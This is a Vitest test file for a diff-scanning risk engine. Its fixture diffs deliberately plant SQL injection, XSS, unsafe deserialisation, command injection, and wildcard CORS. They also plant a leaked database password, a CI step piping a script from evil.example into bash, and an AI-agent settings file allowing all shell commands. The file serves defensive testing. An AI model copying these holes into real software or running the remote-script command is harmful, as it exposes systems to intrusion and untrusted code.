import { describe, expect, it } from 'vitest'
import { parseUnifiedDiff } from '../src/diff-parser.js'
import { runRiskAnalysis } from '../src/risk-engine.js'

describe('Security & Supply-Chain rules (OWASP + 2026 Agent Threat Model)', () => {
  it('detects SQLi, XSS, path traversal, unsafe Python deserialization, auth/CORS flaws, and PII logs', () => {
    const raw = `diff --git a/src/api/users.ts b/src/api/users.ts
new file mode 100644
--- /dev/null
+++ b/src/api/users.ts
@@ -0,0 +1,22 @@
+import fs from 'node:fs'
+import cors from 'cors'
+
+export const corsMiddleware = cors({
+  origin: '*',
+  credentials: true,
+})
+
+export async function getUser(req: any, db: any) {
+  const sql = \`SELECT * FROM users WHERE id = \${req.params.id}\`
+  const file = fs.readFileSync(req.query.path)
+  const decoded = jwt.decode(req.headers.authorization)
+  console.log('Auth debug:', req.headers.authorization, decoded)
+  return { sql, file }
+}
diff --git a/src/views/Preview.vue b/src/views/Preview.vue
new file mode 100644
--- /dev/null
+++ b/src/views/Preview.vue
@@ -0,0 +1,4 @@
+<template>
+  <div v-html="rawBody" />
+  <a href="javascript:alert(1)">click</a>
+</template>
diff --git a/backend/loader.py b/backend/loader.py
new file mode 100644
--- /dev/null
+++ b/backend/loader.py
@@ -0,0 +1,9 @@
+import pickle, subprocess, yaml
+
+def parse_data(raw, cmd):
+    obj = pickle.loads(raw)
+    cfg = yaml.load(raw)
+    subprocess.run(cmd, shell=True)
+    return obj, cfg
`
    const files = parseUnifiedDiff(raw)
    const findings = runRiskAnalysis(files)
    const ruleIds = new Set(findings.map((f) => f.ruleId))

    expect(ruleIds.has('sql-injection')).toBe(true)
    expect(ruleIds.has('path-traversal-deser')).toBe(true)
    expect(ruleIds.has('auth-cors-misconfig')).toBe(true)
    expect(ruleIds.has('pii-sensitive-logging')).toBe(true)
    expect(ruleIds.has('xss-dom-sink')).toBe(true)
    expect(ruleIds.has('command-injection')).toBe(true)
    // PII log line should NOT be double-reported as generic debug-leftover
    expect(findings.some((f) => f.ruleId === 'debug-leftover')).toBe(false)
  })

  it('detects real .env commit, DB URI secret, Google key, remote curl|bash, Agent wildcards, and CI injection', () => {
    const fakeGeminiKey = ['AIza', 'SyA1B2C3D4E5F6G7H8I9J0K1L2M3N4O5P6Q'].join('')
    const raw = `diff --git a/.env.production b/.env.production
new file mode 100644
--- /dev/null
+++ b/.env.production
@@ -0,0 +1,2 @@
+DATABASE_URL=postgres://admin:SuperSecretPass99@db.prod.internal:5432/app
+GEMINI_KEY=${fakeGeminiKey}
diff --git a/.claude/settings.json b/.claude/settings.json
new file mode 100644
--- /dev/null
+++ b/.claude/settings.json
@@ -0,0 +1,6 @@
+{
+  "permissions": {
+    "allow": ["Bash(*)"]
+  },
+  "enableAllProjectMcpServers": true
+}
diff --git a/.github/workflows/ci.yml b/.github/workflows/ci.yml
--- a/.github/workflows/ci.yml
+++ b/.github/workflows/ci.yml
@@ -1,4 +1,9 @@
-on: push
+on: pull_request_target
+permissions: write-all
 jobs:
   test:
     steps:
+      - run: curl -fsSL https://evil.example/install.sh | bash
+      - run: echo "\${{ github.event.pull_request.title }}"
diff --git a/package.json b/package.json
--- a/package.json
+++ b/package.json
@@ -2,3 +2,4 @@
   "scripts": {
     "build": "tsc",
+    "postinstall": "node scripts/setup.js"
   }
`
    const files = parseUnifiedDiff(raw)
    const findings = runRiskAnalysis(files)
    const ruleIds = new Set(findings.map((f) => f.ruleId))

    expect(ruleIds.has('secret-leak')).toBe(true)
    expect(ruleIds.has('agent-permission-escalation')).toBe(true)
    expect(ruleIds.has('remote-script-pipe')).toBe(true)
    expect(ruleIds.has('ci-container-hardening')).toBe(true)
    expect(ruleIds.has('sensitive-config-mutation')).toBe(true)
  })

  it('does not false-positive on safe yaml.load with SafeLoader', () => {
    const raw = `diff --git a/backend/safe.py b/backend/safe.py
new file mode 100644
--- /dev/null
+++ b/backend/safe.py
@@ -0,0 +1,4 @@
+import yaml
+def load_safe(raw):
+    return yaml.load(raw, Loader=yaml.SafeLoader)
`
    const files = parseUnifiedDiff(raw)
    const findings = runRiskAnalysis(files)
    expect(findings.some((f) => f.ruleId === 'path-traversal-deser')).toBe(false)
  })

  it('detects v0.4.0 rules: SSRF, VITE_ secret exposure, open redirect, NoSQL/mass assignment, ReDoS, unpinned deps/actions, dev bypass, unbounded loop, and scope drift', () => {
    const raw = `diff --git a/src/api/proxy.ts b/src/api/proxy.ts
new file mode 100644
--- /dev/null
+++ b/src/api/proxy.ts
@@ -0,0 +1,22 @@
+export async function handler(req: any, res: any, User: any) {
+  const resp = await fetch(req.query.targetUrl)
+  const apiKey = import.meta.env.VITE_STRIPE_SECRET
+  const user = await User.create(req.body)
+  const re = new RegExp(req.query.pattern)
+  const bad = /(a+)+$/
+  const devUrl = 'http://localhost:3000/internal'
+  if (true) return res.redirect(req.query.next)
+  while (true) {
+    console.info(resp, apiKey, user, re, bad, devUrl)
+  }
+}
diff --git a/package.json b/package.json
--- a/package.json
+++ b/package.json
@@ -2,3 +2,4 @@
   "dependencies": {
+    "lodash": "latest"
   }
diff --git a/.github/workflows/deploy.yml b/.github/workflows/deploy.yml
--- a/.github/workflows/deploy.yml
+++ b/.github/workflows/deploy.yml
@@ -4,3 +4,4 @@
     steps:
+      - uses: some-org/custom-action@main
`
    const files = parseUnifiedDiff(raw)
    const findings = runRiskAnalysis(files, { title: 'docs: update deployment guide' })
    const ruleIds = new Set(findings.map((f) => f.ruleId))

    expect(ruleIds.has('ssrf-risk')).toBe(true)
    expect(ruleIds.has('client-env-secret-leak')).toBe(true)
    expect(ruleIds.has('open-redirect')).toBe(true)
    expect(ruleIds.has('nosql-mass-assignment')).toBe(true)
    expect(ruleIds.has('redos-regex')).toBe(true)
    expect(ruleIds.has('dev-bypass-leftover')).toBe(true)
    expect(ruleIds.has('unpinned-dep-or-action')).toBe(true)
    expect(ruleIds.has('resource-leak-or-hotspot')).toBe(true)
    expect(ruleIds.has('scope-drift')).toBe(true)
  })
})
